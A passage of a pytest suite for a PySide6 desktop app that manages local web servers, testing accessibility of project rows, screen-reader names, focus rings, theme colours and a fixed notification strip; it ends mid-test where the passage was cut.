"""LWSM-1005 INV-6, INV-7, INV-13, INV-15 — the row tells the truth, accessibly.

Headless under QT_QPA_PLATFORM=offscreen (`docs/standards/testing-overrides.md § T6`),
which conftest.py sets when it is unset.
"""

from __future__ import annotations

import dataclasses
import functools
import gc
import json
import logging
import os
import re
import socket
import subprocess
import sys
import threading
import types
from collections import Counter
from collections.abc import Callable, Collection, Iterator, Mapping
from pathlib import Path

import pytest
from PySide6.QtCore import (
    QEvent,
    QObject,
    QPoint,
    QRect,
    QSize,
    Qt,
    QTimer,
    Signal,
)
from PySide6.QtGui import QPalette, QShowEvent
from PySide6.QtWidgets import QApplication, QDialog, QWidgetItem

from banner import message_of
from core_translator import marked
from fake_docker import FakeDocker, container
from lwsm import (
    __version__,
    browsers,
    configfile,
    mainwindow,
    openlink,
    placement,
    registry,
    scanner,
    themefile,
    update,
    update_key,
)
from lwsm import controller as controller_module
from lwsm import profile as profile_module
from lwsm.__main__ import build_window
from lwsm.browsers import Browser
from lwsm.compose import UP
from lwsm.configfile import (
    MAX_DISPLAY_NAME_CHARS,
    ConfigFileError,
    ConfigFileNotDurable,
    display_text,
)
from lwsm.controller import (
    RUNNING_STATES,
    ProjectController,
    ProjectStatus,
    wait_for_abandoned_pools,
)
from lwsm.mainwindow import MIN_TARGET_PX, STATE_GLYPHS, MainWindow, ProjectRow
from lwsm.message import Message, why
from lwsm.message import shown as drawn
from lwsm.placement import Rect
from lwsm.ports import PortProbe, PortSnapshot, ProbeError
from lwsm.registry import (
    LauncherKind,
    LoadResult,
    ProjectRecord,
    RegistryError,
    RegistryMissing,
)
from lwsm.settings import Settings, SettingsError, SettingsNotDurable
from lwsm.theme import (
    DEFAULT_THEME,
    FOLLOW_SYSTEM,
    THEMES,
    Theme,
    imported_theme,
)
from lwsm.themefile import ThemeStore, read_theme
from lwsm.trust import LauncherUntrusted
from lwsm.usage import Usage
from theme_samples import fog, harbour, recoloured, theme_of, write_json

pytestmark = pytest.mark.gui


# The pid the fakes agree is "our child's group". Any value; what matters is
# that a test can name a DIFFERENT one and mean a stranger (LWSM-1167).
OUR_PID = 4242


# The holder ordinary tests mean by "a server is answering" when it is not our
# child: the project's own login service, which ADR-0003 calls `running
# (managed)`. Without it every such holder is a stranger, which ADR-0004 calls
# `port blocked` (LWSM-1011). Tests about another holder patch these themselves.
@pytest.fixture(autouse=True)
def _holders_are_the_projects_own_service(monkeypatch) -> None:
    monkeypatch.setattr(controller_module, "looks_like", lambda pid, project: True)
    monkeypatch.setattr(
        controller_module, "unit_for_pid", lambda pid: "project-own.service"
    )
    monkeypatch.setattr(
        controller_module, "unit_belongs_to", lambda unit, project: True
    )


class FakeProbe:
    def __init__(
        self,
        *ports: int,
        holder: int | None = OUR_PID,
        holders: dict[int, int] | None = None,
    ) -> None:
        self.listening = set(ports)
        # Who the socket table says holds each listening port. Defaults to us,
        # so the existing tests keep meaning what they meant; `holder=<other>`
        # is a stranger and `holder=None` is a holder the kernel will not name.
        # `holders=` sets them per port, which is what it takes to put one
        # managed row beside one foreign row in a single fixture.
        self.holder = holder
        self.holders = holders

    def snapshot(self, sockets: Collection[str] = ()) -> PortSnapshot:
        if self.holders is not None:
            return PortSnapshot(frozenset(self.listening), dict(self.holders))
        found = {} if self.holder is None else {p: self.holder for p in self.listening}
        return PortSnapshot(frozenset(self.listening), found)


@dataclasses.dataclass(frozen=True)
class FakePortFinding:
    port: int
    # The merge stores all three since LWSM-1385; the defaults keep every
    # earlier test's one-argument form.
    rule: registry.PortRule = registry.PortRule.EXPLICIT
    source: str = "start.sh"


@dataclasses.dataclass(frozen=True)
class FakeDetected:
    """`scanner.DetectedProject` as `registry.merge` sees it (its Protocol)."""

    path: Path
    name: str
    kind: LauncherKind = LauncherKind.SHELL
    argv: tuple[str, ...] = ("./start.sh",)
    unit: str | None = None
    port: FakePortFinding | None = None
    port_conflicts: tuple[FakePortFinding, ...] = ()
    read_cleanly: bool = False  # `port=None` stays "could not tell" (LWSM-1309)


@dataclasses.dataclass(frozen=True)
class FakeScanResult:
    projects: tuple[FakeDetected, ...] = ()
    timed_out: bool = False
    unlistable_roots: tuple[Path, ...] = ()
    units_unavailable: bool = False
    skipped: tuple[str, ...] = ()


def record(name: str, port: int | None) -> ProjectRecord:
    return ProjectRecord(
        path=Path(f"/srv/{name}"), name=name, port=port, port_override=None
    )


@pytest.fixture
def built() -> Iterator[list[ProjectController]]:
    controllers: list[ProjectController] = []
    yield controllers
    for controller in controllers:
        controller.stop()


def build_controller(
    built, records, probe, managed=None, *, supervisor=None, clock=None
) -> ProjectController:
    """A controller the `built` fixture will stop in teardown (§ T5, INV-16).

    `managed` names the projects the supervisor holds a handle for; None gives
    a controller supervising nothing, which is what most of these tests want.
    Since LWSM-1197 Stop and Restart are gated on ownership as Open already
    was, so a test about those three has to say who owns what. `supervisor`
    replaces that one outright, and `clock` is the controller's own.
    """
    if supervisor is None and managed is not None:
        supervisor = ManagingSupervisor(managed)
    controller = ProjectController(records, probe, supervisor, clock=clock)
    built.append(controller)
    return controller


def window_for(
    qtbot, built, records, probe, managed=None
) -> tuple[MainWindow, ProjectController]:
    controller = build_controller(built, records, probe, managed)
    window = MainWindow(controller, Theme.default(), [])
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    return window, controller


def rows_of(window: MainWindow) -> list:
    return list(window._rows.values())


# --- LWSM-1345, LWSM-1579: window-level feedback, in a fixed strip -----------


def _noticed_window(qtbot, built) -> MainWindow:
    """Two rows and an AppImage's update context, shown, so both notices can
    appear beside rows that could be pushed."""
    controller = build_controller(built, two_rows(), FakeProbe(5005))
    updates = mainwindow.UpdateContext(
        appimage="/apps/LocalWebServerManager.AppImage",
        installed=(0, 5, 1),
        check_on_start=False,
        skipped=None,
        save_skip=[].append,
    )
    window = MainWindow(controller, Theme.default(), [], updates=updates)
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    with qtbot.waitExposed(window):
        window.show()
    return window


def _settled_layout(window: MainWindow) -> list:
    """Where the window's fixed parts are, once Qt has laid out any change."""
    QApplication.processEvents()
    first_row = window._ordered_rows()[0]
    return [window.size()] + [
        (widget.mapTo(window, QPoint(0, 0)), widget.size())
        for widget in (window._filter, window._scroll, first_row)
    ]


def test_a_notice_coming_or_going_moves_nothing(qtbot, built, release_key) -> None:
    """The user, 2026-11-18: nothing in the window moves when a notice comes
    or goes; only a change of window size may move things. The two banners
    that sat above the list pushed every row down by one banner each."""
    window = _noticed_window(qtbot, built)
    before = _settled_layout(window)

    window.set_status_message("Saved")
    assert _settled_layout(window) == before, "a message moved the window's parts"
    _offer(window, (0, 6, 0))
    assert _settled_layout(window) == before, "an update offer moved them"
    window.set_status_message(" ".join(["long"] * 400))
    assert _settled_layout(window) == before, "a long message moved them"
    window.set_status_message("")
    window._skip_update((0, 6, 0))
    assert _settled_layout(window) == before, "clearing the notices moved them"


def test_notices_show_in_a_strip_below_the_list(qtbot, built, release_key) -> None:
    """Below the list and the log panel, at the foot of the window (the user,
    2026-11-18, replacing the 2026-10-01 banner above the list). Empty, it
    says so rather than reading as a layout gap. No status bar: the strip is
    the one notice channel.
    """
    from PySide6.QtWidgets import QStatusBar

    window = _noticed_window(qtbot, built)
    assert window._no_notices.isVisibleTo(window)
    assert window._no_notices.text() == "No notifications."
    assert message_of(window) == ""

    window.set_status_message("The text size cannot be changed on this desktop")

    assert message_of(window) == "The text size cannot be changed on this desktop"
    assert not window._no_notices.isVisibleTo(window)
    QApplication.processEvents()
    strip_top = window._notices.mapTo(window, QPoint(0, 0)).y()
    list_bottom = window._scroll.mapTo(window, QPoint(0, window._scroll.height())).y()
    assert strip_top >= list_bottom, "the strip is not below the list"
    outer = window._outer
    assert outer.indexOf(window._notices) > outer.indexOf(window._log_panel), (
        "the strip is not below the log panel"
    )
    assert window.findChild(QStatusBar) is None, "a status bar was still built"

    window.set_status_message("")
    assert window._no_notices.isVisibleTo(window)


@pytest.mark.parametrize("percent", [100, 200])
def test_two_notices_fit_and_a_long_one_scrolls_inside_the_strip(
    qtbot, built, release_key, percent
) -> None:
    """Room for two one-line notices at any text size; more scrolls inside the
    strip, whose height a message never changes (the user, 2026-11-18). At
    200 % the strip is re-measured, since a text-size change is the user
    changing the window."""
    window = _noticed_window(qtbot, built)
    window.set_text_scale(percent, remember=False)
    QApplication.processEvents()
    height = window._notices.height()
    bar = window._notice_scroll.verticalScrollBar()

    window.set_status_message("Saved")
    _offer(window, (0, 6, 0))
    QApplication.processEvents()
    assert bar.maximum() == 0, (
        f"two one-line notices overflow the strip by {bar.maximum()} px at {percent} %"
    )

    window.set_status_message(" ".join(["long"] * 400))
    # Qt lays wrapped text out over two event passes; the app's loop runs both
    # at once. Never settling is the clipped case. The bar must show, too, or
    # nothing tells the user the message goes on.
    qtbot.waitUntil(lambda: bar.maximum() > 0 and bar.isVisible(), timeout=1000)
    assert window._notices.height() == height


def test_the_strips_buttons_come_last_in_tab_order(qtbot, built, release_key) -> None:
    """`testing-overrides.md § T8`: tab order follows visual order. Rows join
    the focus chain after the window is built, so a strip at the foot of the
    window is reached before the rows above it unless it is placed."""
    window = _noticed_window(qtbot, built)
    window.set_status_message("Saved")
    _offer(window, (0, 6, 0))
    QApplication.processEvents()

    stops = tab_stops(window)

    assert stops[-2:] == [window._banner_dismiss, window._update_banner_open], [
        stop.accessibleName() or type(stop).__name__ for stop in stops
    ]


def test_the_banner_draws_markup_as_text(qtbot, built) -> None:
    """A message carries names from hand-edited files and scanned folders.
    The status bar drew markup literally (LWSM-1005 spec, measured); a
    `QLabel` defaults to `AutoText` and would render it, so a project name
    could restyle or forge the message. Measured by width rather than by
    the format property: drawn literally, `<b>bold</b>` is far wider than
    `bold`; rendered, the two are about the same.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    label = window._banner_text

    window.set_status_message("bold")
    plain = label.sizeHint().width()
    window.set_status_message("<b>bold</b>")
    marked = label.sizeHint().width()

    assert marked > plain * 2, (
        f"'<b>bold</b>' is {marked} px against {plain} px for 'bold': the "
        "banner rendered the markup instead of showing it"
    )


def test_dismiss_hides_the_banner_and_an_empty_message_shows_none(qtbot, built) -> None:
    """Dismissable, as the user asked: the message stays until it is dismissed
    or replaced, rather than timing out while a magnifier is elsewhere."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    assert message_of(window) == "", "a banner showed before any message"

    window.set_status_message("Saved")
    assert window._banner_dismiss.accessibleName() == "Dismiss message"
    qtbot.mouseClick(window._banner_dismiss, Qt.MouseButton.LeftButton)
    assert message_of(window) == ""

    window.set_status_message("Saved")
    window.set_status_message("")
    assert message_of(window) == ""


@pytest.mark.parametrize("other_notice", [True, False], ids=["offer-shown", "alone"])
def test_a_notice_going_keeps_focus_in_the_strip(
    qtbot, built, release_key, other_notice
) -> None:
    """review-code 2026-11-18 L01-H1. Hiding the focused Dismiss let Qt move
    focus on through the chain, and the strip is last in it, so focus wrapped
    to the filter box at the top of the window: a jump across the screen
    under the user's magnifier on every dismiss. Focus stays in the strip:
    the other notice's button, else the strip itself.
    """
    window = _noticed_window(qtbot, built)
    with qtbot.waitActive(window):
        window.activateWindow()
    if other_notice:
        _offer(window, (0, 6, 0))
    window.set_status_message("Saved")
    window._banner_dismiss.setFocus()
    assert window._banner_dismiss.hasFocus()

    qtbot.keyClick(window._banner_dismiss, Qt.Key.Key_Space)

    assert message_of(window) == ""
    expected = window._update_banner_open if other_notice else window._notice_scroll
    assert window.focusWidget() is expected, window.focusWidget()


def test_the_offer_going_keeps_focus_in_the_strip(qtbot, built, release_key) -> None:
    """The offer's row hides on Skip or install while What's new is still the
    window's focus widget (L01-H1's second path); focus moves to the message's
    Dismiss beside it, not wherever Qt would wrap to."""
    window = _noticed_window(qtbot, built)
    with qtbot.waitActive(window):
        window.activateWindow()
    window.set_status_message("Saved")
    _offer(window, (0, 6, 0))
    window._update_banner_open.setFocus()

    window._skip_update((0, 6, 0))

    assert window._update_banner.isHidden()
    assert window.focusWidget() is window._banner_dismiss, window.focusWidget()


def test_the_strip_is_a_named_stop_with_a_visible_ring(
    qtbot, built, release_key
) -> None:
    """review-code 2026-11-18 L01-M1. The strip's scroller is a tab stop, and
    the place focus lands when the last notice goes, so it needs a name
    (`§ O8` clause 1) and a ring a magnifier can see (clause 2). Asserted by
    rendering, as `test_focus_is_visible_not_merely_held` is: a frameless
    scroll area held focus and painted nothing."""
    window = _noticed_window(qtbot, built)
    with qtbot.waitActive(window):
        window.activateWindow()
    strip = window._notice_scroll
    assert strip.accessibleName() == "Notifications"

    strip.clearFocus()
    unfocused = strip.grab().toImage()
    focus_by_keyboard(qtbot, strip)
    focused = strip.grab().toImage()

    perimeter = 2 * (strip.width() + strip.height())
    assert changed_pixels(unfocused, focused) > perimeter, (
        "the strip shows no ring when the keyboard reaches it"
    )


# --- INV-6: state as a word, and no glyph in the accessible name --------------


@pytest.mark.parametrize(
    ("port", "listening", "expected"),
    [
        (5005, [5005], ProjectStatus.RUNNING),
        (5005, [], ProjectStatus.STOPPED),
        (None, [], ProjectStatus.UNKNOWN),
    ],
)
def test_state_is_a_word_not_only_colour(
    qtbot, built, port, listening, expected
) -> None:
    window, _ = window_for(qtbot, built, [record("a", port)], FakeProbe(*listening))
    row = rows_of(window)[0]

    # Strip colour and glyph and the state is still readable — the greyscale
    # test design-accessibility.md § Accessibility makes the blunt version of.
    assert row._state.text() == str(expected)
    assert str(expected) in row.accessibleName()

    # A name built from the raw state cell would announce "black circle,
    # running, …" to a screen reader.
    for glyph in STATE_GLYPHS.values():
        assert glyph not in row.accessibleName(), row.accessibleName()


def test_accessible_name_never_says_port_none(qtbot, built) -> None:
    window, _ = window_for(qtbot, built, [record("a", None)], FakeProbe())
    name = rows_of(window)[0].accessibleName()

    assert "None" not in name
    assert name == "unknown, no port, named a"


def test_accessible_name_carries_the_word_port(qtbot, built) -> None:
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    assert (
        rows_of(window)[0].accessibleName() == "running, port 5005 (confirmed), named a"
    )


def test_a_row_is_keyboard_focusable(qtbot, built) -> None:
    from PySide6.QtCore import Qt

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    assert rows_of(window)[0].focusPolicy() == Qt.FocusPolicy.StrongFocus


# --- LWSM-1071: the AT tree is the surface a screen reader walks --------------


def accessible_children(widget) -> list[str]:
    """Every name Orca would find walking down from this widget.

    The row's own accessible name is not this surface. INV-6 asserted the name
    (correctly) while the glyph was exposed as a *child* named '●' — a test
    reading only the parent cannot see what a screen reader announces.
    """
    from PySide6.QtGui import QAccessible

    interface = QAccessible.queryAccessibleInterface(widget)
    assert interface is not None, "the row must be in the accessibility tree"
    return [
        interface.child(index).text(QAccessible.Text.Name)
        for index in range(interface.childCount())
    ]


@pytest.mark.parametrize(
    ("port", "listening"), [(5005, [5005]), (5005, []), (None, [])]
)
def test_the_glyph_is_never_a_child_of_the_accessibility_tree(
    qtbot, built, port, listening
) -> None:
    window, _ = window_for(qtbot, built, [record("a", port)], FakeProbe(*listening))
    row = rows_of(window)[0]

    names = accessible_children(row)
    for glyph in STATE_GLYPHS.values():
        assert glyph not in names, (
            f"a screen reader walking the row's children finds {glyph!r}: {names}"
        )


@pytest.mark.parametrize(
    ("port", "listening", "status"),
    [
        (5005, [5005], ProjectStatus.RUNNING),
        (5005, [], ProjectStatus.STOPPED),
        (None, [], ProjectStatus.UNKNOWN),
    ],
)
def test_the_glyph_is_still_painted_after_leaving_the_label(
    qtbot, built, port, listening, status
) -> None:
    """Removing the glyph from the AT tree must not remove it from the screen.

    `design-accessibility.md § Accessibility` requires three redundant
    signals — word, colour and glyph — and every assertion above this one
    would pass just as happily if the glyph had simply been deleted. So this
    looks at the pixels.
    """
    window, _ = window_for(qtbot, built, [record("a", port)], FakeProbe(*listening))
    row = rows_of(window)[0]
    with qtbot.waitExposed(window):
        window.show()

    assert row._glyph_text == STATE_GLYPHS[status]
    with_glyph = row.grab().toImage()

    # Blank it and re-render: the difference IS the glyph. An exact-colour match
    # would only work for the filled '●' — '○' and '?' are antialiased strokes,
    # so no pixel in them equals the pure token colour.
    row._glyph_text = ""
    without_glyph = row.grab().toImage()

    changed = sum(
        1
        for y in range(with_glyph.height())
        for x in range(row._glyph_x, row._glyph_x + row._glyph_width)
        if with_glyph.pixel(x, y) != without_glyph.pixel(x, y)
    )
    assert changed > 0, (
        f"nothing is drawn in the glyph column for {status}: the glyph left the "
        f"accessibility tree and the screen with it"
    )


@pytest.mark.parametrize(
    "direction",
    [Qt.LayoutDirection.LeftToRight, Qt.LayoutDirection.RightToLeft],
    ids=["ltr", "rtl"],
)
def test_the_glyph_sits_beside_the_state_word_in_either_direction(
    qtbot, built, direction
) -> None:
    """LWSM-1476. The box layout mirrors in a right-to-left layout, so the
    state word moves to the right edge; a glyph still painted at the left
    sat a whole row away from the word it belongs to.

    Measured from the pixels, over the whole row width, so it holds whatever
    `_glyph_x` says: blank the glyph, re-render, and the difference is where
    the glyph was. Both directions, so a glyph hardwired to either side
    fails one.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    window.setLayoutDirection(direction)
    row = rows_of(window)[0]
    with qtbot.waitExposed(window):
        window.show()
    qtbot.waitUntil(lambda: row.layoutDirection() == direction, timeout=2000)

    with_glyph = row.grab().toImage()
    row._glyph_text = ""
    without_glyph = row.grab().toImage()
    xs = [
        x
        for y in range(with_glyph.height())
        for x in range(with_glyph.width())
        if with_glyph.pixel(x, y) != without_glyph.pixel(x, y)
    ]
    assert xs, "no glyph was painted"

    word = row._state.geometry()
    if direction == Qt.LayoutDirection.RightToLeft:
        assert min(xs) >= word.right(), "the glyph is not on the word's right"
        gap = min(xs) - word.right()
    else:
        assert max(xs) <= word.left(), "the glyph is not on the word's left"
        gap = word.left() - max(xs)
    assert gap <= row._glyph_width, f"the glyph is {gap} px from its word"


def test_the_state_word_is_still_coloured_from_the_theme(qtbot, built) -> None:
    """LWSM-1077 moved the colour from composed CSS to a generated style sheet
    selecting on a dynamic property. This pins that the sheet reaches the label
    at all; the two tests below pin that the right rule wins — and only those
    two can see a missing re-polish, which this one stays green through.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    label = rows_of(window)[0]._state
    assert label.text() == "running"

    themed = label.grab().toImage()

    # Strip the generated sheet and re-polish: the difference is what the theme
    # layer contributes. Comparing against a pure token colour instead does not
    # work — the word's strokes are antialiased, so no pixel equals it exactly.
    window.setStyleSheet("")
    label.style().unpolish(label)
    label.style().polish(label)
    unthemed = label.grab().toImage()

    assert themed != unthemed, (
        "the state word renders identically with and without the theme's style "
        "sheet — the generated rules are not reaching it"
    )


def ink_colours(label) -> Counter[str]:
    """The colours a label's *text* contributes, counted, background excluded.

    Two steps, and both were forced by a version of this that could not fail:

    - **Antialiasing is turned off first.** With it on, a one-character label
      rendered 0 pixels of a pure `#ff00ff` out of 119 and the ink spanned 40
      distinct colours including near-white subpixel fringe.
      `test_the_state_word_is_still_coloured_from_the_theme` records the same
      thing and dodges it by diffing two renders. Off, the ink is exactly one
      colour and the token can be asserted rather than approximated.
    - **The text is blanked and re-rendered to isolate the ink.** A first
      version took the nearest pixel of the whole grab and *passed against the
      unfixed code*, because the label's background was Fusion's light grey,
      which sat nearer a near-white dark-theme token than the black text did.
    """
    from PySide6.QtGui import QColor, QFont

    crisp = QFont(label.font())
    crisp.setStyleStrategy(QFont.StyleStrategy.NoAntialias)
    label.setFont(crisp)

    text = label.text()
    with_text = label.grab().toImage()
    label.setText("")
    without_text = label.grab().toImage()
    label.setText(text)
    return Counter(
        QColor(with_text.pixel(x, y)).name()
        for y in range(with_text.height())
        for x in range(with_text.width())
        if with_text.pixel(x, y) != without_text.pixel(x, y)
    )


def test_the_theme_reaches_the_cells_not_only_the_window(qtbot, built) -> None:
    """INV-24 — a palette set on the window reached the window and nothing in it.

    `setStyleSheet` installs `QStyleSheetStyle`, which re-resolves every
    descendant's palette from the **application** palette and discards the one
    just set on the widget. Verified on live widgets before the fix: `window`
    carried `WindowText=#1b1b1f` while `centralWidget`, the row and the name and
    port labels all carried Fusion's `#000000`.

    The light default hides it, which is why it survived three reviews: Fusion's
    black is *darker* than the `text` token, so contrast is accidentally better.
    A dark theme makes it visible at once — name and port rendered at 1.25:1 and
    1.27:1 against § T8's 4.5:1 floor, i.e. invisible, for a primary user who is
    partially sighted. So this test uses a dark theme, deliberately: under the
    default palette it cannot fail.

    Measured on 2026-08-07: the name cell's ink was **80 pixels of exactly
    `#000000`** before the fix and **80 pixels of exactly `#eef0ff`** after, so
    this asserts the token itself rather than a tolerance.
    """
    from dataclasses import replace

    dark = replace(
        Theme.default(),
        window="#16161a",
        base="#1e1e24",
        alt_base="#26262e",
        text="#eef0ff",
        is_dark=True,
    )
    controller = build_controller(built, [record("aaaa", 5005)], FakeProbe(5005))
    window = MainWindow(controller, dark, [])
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    with qtbot.waitExposed(window):
        window.show()

    ink = ink_colours(rows_of(window)[0]._name)

    assert ink, "the name cell rendered no text at all"
    assert set(ink) == {dark.text}, (
        f"the name cell's ink is {dict(ink)}, not the theme's text token "
        f"{dark.text} — the palette reached the window and not the cell"
    )


def shown(qtbot, window):
    with qtbot.waitExposed(window):
        window.show()
    return window


def render_with_common_text(label, text: str = "MMMM"):
    """Grab a state label with its text forced to a fixed string.

    Two statuses render different *words* as well as different colours, so
    comparing them directly proves nothing about colour. Forcing the same text
    leaves the state token as the only thing that can still differ.
    """
    label.setText(text)
    return label.grab().toImage()


def test_the_state_word_takes_its_colour_from_the_status(qtbot, built) -> None:
    running = shown(
        qtbot, window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))[0]
    )
    stopped = shown(
        qtbot, window_for(qtbot, built, [record("a", 5005)], FakeProbe())[0]
    )

    assert render_with_common_text(
        rows_of(running)[0]._state
    ) != render_with_common_text(rows_of(stopped)[0]._state), (
        "running and stopped render the same colour — the token never reached the word"
    )


def test_a_status_change_repaints_the_word_in_the_new_token(qtbot, built) -> None:
    """A row that *changed* into a state must render like one built in it.

    Compared against a row born in the target state, with the text forced the
    same, so neither the initial polish nor the differing word can carry the
    assertion.
    """
    probe = FakeProbe(5005)
    window, controller = window_for(qtbot, built, [record("a", 5005)], probe)
    shown(qtbot, window)

    probe.listening.clear()
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    changed = rows_of(window)[0]._state
    assert changed.text() == "stopped"

    born = shown(qtbot, window_for(qtbot, built, [record("a", 5005)], FakeProbe())[0])
    fresh = rows_of(born)[0]._state

    assert render_with_common_text(changed) == render_with_common_text(fresh), (
        "a row that changed into 'stopped' renders differently from one built "
        "as 'stopped' — the new state token was never applied"
    )


def test_the_row_exposes_its_cells_and_its_buttons(qtbot, built) -> None:
    """The count is the assertion that would have caught this: the row exposed
    four children, and setAccessibleName("") did not remove the fourth —
    QAccessibleDisplay falls back to QLabel::text() when the name is empty.

    The buttons joined the list with LWSM-1010 and LWSM-1016, and are asserted
    **by exact name**, not merely counted. Each carries the project's name,
    because three rows of a bare "Start" leave a screen-reader user with three
    identical controls and no way to tell which is which (`§ O8`). The
    decorative glyph is still absent, which is what this test was written for.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    names = accessible_children(rows_of(window)[0])

    assert names == [
        "running",
        "a",
        "port 5005 (confirmed)",
        # LWSM-1187's browser picker. A control, so it carries its own name
        # rather than joining the row's announcement -- and it is present on
        # every row whether or not any browser is installed, because the
        # default entry always exists (LWSM-1315 shortened it, L06-L1 to "Auto").
        "Auto",
        "Start a",
        "Stop a",
        "Restart a",
        "Open a in a browser",
    ], names
    assert not any(glyph in name for name in names for glyph in STATE_GLYPHS.values())


# --- LWSM-1076: announced once per change, not once per second ----------------


@pytest.fixture
def announcements(monkeypatch):
    """Count the name-change notifications a screen reader would receive.

    `QAccessible.installUpdateHandler` — the observing seam Qt provides — is not
    exposed in PySide6, and AT-SPI is not reachable headless, so this models
    what the bus receives from the two sources that reach it:

    - **`setAccessibleName` with a different name.** Qt sends `NameChanged`
      itself, and sends nothing for an equal name. Measured on the bus
      2026-11-05 (LWSM-1477), PySide6 6.12 on a private Xvfb and AT-SPI bus:
      five changes gave five events, five equal names gave none. Until then
      this fixture counted only the manual event below, which is how a state
      change announced twice stayed green.
    - **A `NameChanged` the window raises by hand**, through
      `QAccessible.updateAccessibility`.
    """
    from PySide6.QtGui import QAccessible

    raised: list[object] = []

    # A subclass, so what the window also reaches through this name — its
    # factory's `installFactory` and `Role` — is the real thing. A bare class
    # failed whichever test built the first window, or ran the first factory
    # call, under this fixture.
    class CountingAccessible(QAccessible):
        @staticmethod
        def updateAccessibility(event) -> None:
            if event.type() == QAccessible.Event.NameChanged:
                raised.append(event.object())

    original = mainwindow.ProjectRow.setAccessibleName

    def counting_set_name(self, name: str) -> None:
        if name != self.accessibleName():
            raised.append(self)
        original(self, name)

    monkeypatch.setattr(mainwindow, "QAccessible", CountingAccessible)
    monkeypatch.setattr(mainwindow.ProjectRow, "setAccessibleName", counting_set_name)
    return raised


def test_a_state_change_is_announced(qtbot, built, announcements) -> None:
    """`design-accessibility.md § Accessibility` promises "a state change
    announces itself once" — once, so not also by a hand-raised event on top
    of the one `setAccessibleName` already sends (LWSM-1477)."""
    probe = FakeProbe(5005)
    window, controller = window_for(qtbot, built, [record("a", 5005)], probe)
    announcements.clear()

    probe.listening.clear()
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    assert rows_of(window)[0]._state.text() == "stopped"
    assert len(announcements) == 1, (
        f"a state change raised {len(announcements)} announcements, expected 1"
    )


def test_an_unchanged_row_is_never_re_announced(qtbot, built, announcements) -> None:
    """The naive half of this fix turns a once-a-second no-op into a
    once-a-second re-announcement of every unchanged row — the failure INV-13
    exists to prevent, arriving by another route.

    `_sync_rows` calls `update_from` on every row on every signal, and
    `QLabel::setText` short-circuits where setStyleSheet and setAccessibleName
    do not. Spec § 4.4: "the changed rows' text and tokens only".
    """
    probe = FakeProbe(5005)
    window, controller = window_for(qtbot, built, [record("a", 5005)], probe)
    row = rows_of(window)[0]
    announcements.clear()

    # Three ticks with nothing changing, driven through the row directly so the
    # controller's own signal suppression cannot be what makes this pass.
    for _ in range(3):
        row.update_from(controller.rows()[0])

    assert announcements == [], (
        f"{len(announcements)} announcements for a row that did not change"
    )


# --- LWSM-1074: a wide window must not scatter the row ------------------------

# LWSM-1032's own acceptance: "assert name, state, port and controls all fall
# inside a 600 px-wide window". A magnifier user pans; content that spreads to
# the window's full width turns reading one row into a sweep and a memory test,
# which design-accessibility.md § Accessibility names as an anti-pattern outright.
READABLE_BAND_PX = 600


def lens_edge(row) -> int:
    """Where the row's controls end, less the room kept for the CPU and memory
    figure: the user chose that figure after the port knowing it widens the
    row past the band, so the band now holds everything else (LWSM-1556)."""
    return row.open_button.geometry().right() - row._port.usage_reserve()


def test_the_row_stays_grouped_when_the_window_is_wide(qtbot, built) -> None:
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    window.resize(1400, window.height())
    qtbot.waitUntil(lambda: window.width() == 1400, timeout=2000)
    row = rows_of(window)[0]

    right_edge = row._port.geometry().right()
    assert right_edge <= READABLE_BAND_PX, (
        f"at {window.width()} px wide the port cell ends at x={right_edge}, "
        f"outside the {READABLE_BAND_PX} px band the row must stay inside"
    )


def test_the_cells_keep_their_order_and_do_not_overlap(qtbot, built) -> None:
    """Guards the fix from the obvious over-correction — collapsing the stretch
    could just as easily pile the cells on top of each other."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    window.resize(1400, window.height())
    qtbot.waitUntil(lambda: window.width() == 1400, timeout=2000)
    row = rows_of(window)[0]

    state, name, port = row._state, row._name, row._port
    assert state.geometry().right() <= name.geometry().left()
    assert name.geometry().right() <= port.geometry().left()


# --- LWSM-1070: focusable is not the same as showing where the focus is -------


def changed_pixels(first, second) -> int:
    assert first.size() == second.size(), "compare like with like"
    return sum(
        1
        for y in range(first.height())
        for x in range(first.width())
        if first.pixel(x, y) != second.pixel(x, y)
    )


def focus_by_keyboard(qtbot, row) -> None:
    """Move focus onto `row` with a real Backtab from the next control.

    The ring is drawn only for keyboard focus (LWSM-1425), and Qt sets the
    window's `WA_KeyboardFocusChange` on a real Tab key, never on `setFocus`,
    whatever reason it is given (CLAUDE.md's `QStyleOption` trap).
    """
    after = row.nextInFocusChain()
    while not (after.focusPolicy() & Qt.FocusPolicy.TabFocus and after.isVisible()):
        after = after.nextInFocusChain()
    after.setFocus()
    qtbot.keyClick(after, Qt.Key.Key_Backtab)
    assert row.hasFocus(), "Backtab did not land on the row"


def test_focus_is_visible_not_merely_held(qtbot, built) -> None:
    """The row paints its own focus ring, because `QFrame` paints no
    focus indicator: `StyledPanel` never consults `State_HasFocus`.

    Asserted by rendering, because every property this could check instead —
    focusPolicy, hasFocus — was already true while the two images were
    byte-identical and Tab moved an invisible caret.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    # Both are context managers. Called bare they construct a waiter and wait
    # for nothing, which leaves the window inactive — and an inactive window
    # makes hasFocus() false, so the ring never paints and the test compares
    # two unfocused renders and passes for the wrong reason.
    with qtbot.waitExposed(window):
        window.show()
